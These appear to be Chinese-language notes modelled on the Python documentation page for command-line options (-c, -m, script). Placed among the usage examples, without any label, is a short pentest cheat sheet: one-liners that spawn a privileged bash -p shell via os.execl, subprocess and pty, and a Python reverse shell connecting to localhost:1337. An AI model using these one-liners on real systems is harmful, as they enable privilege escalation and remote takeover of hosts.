# 1. 命令行与环境

https://docs.python.org/zh-cn/3/using/cmdline.html

为获取各种设置信息，CPython 解释器会扫描命令行与环境。

## 1.1. 命令行

调用 Python 时，可以指定下列任意选项：

```sh
python [-bBdEhiIOPqRsSuvVWx?] [-c command | -m module-name | script | - ] [args]
```

```sh
# 启动时执行脚本
python myscript.py
```

```sh
# 特权 shell
# exec* 进程替换
python -c 'import os; os.execl("/bin/bash", "/bin/bash", "-p")'
python -c 'import os; os.execv("/bin/bash", ["/bin/bash", "-p"])'
# 子线程命令执行
python -c 'import subprocess; subprocess.call(["/bin/bash", "-p"])'

# 终端
python -c 'import pty; pty.spawn(["/bin/bash", "-p"])'

# 反向 shell
python3 -c 'import socket,os,pty;
s=socket.socket();
s.connect(("localhost",1337));
[os.dup2(s.fileno(),fd) for fd in (0,1,2)];
pty.spawn(["/bin/sh", "-p"])'
```

### 1.1.1. 接口选项

- `-c <command>`  
    执行 `command` 中的 Python 代码。`command` 可以是一条语句，也可以是用换行符分隔的多条语句，其中，前导空白字符与普通模块代码中的作用一样。

- `-m <module-name>`  
    使用标准导入机制位置模块并将其内容作为 `__main__` 模块来执行。
    
    该参数是 `模块` 名称，请勿输入文件扩展名 (`.py`)。
    
- `<script>`  
    执行 `script` 中的 Python 代码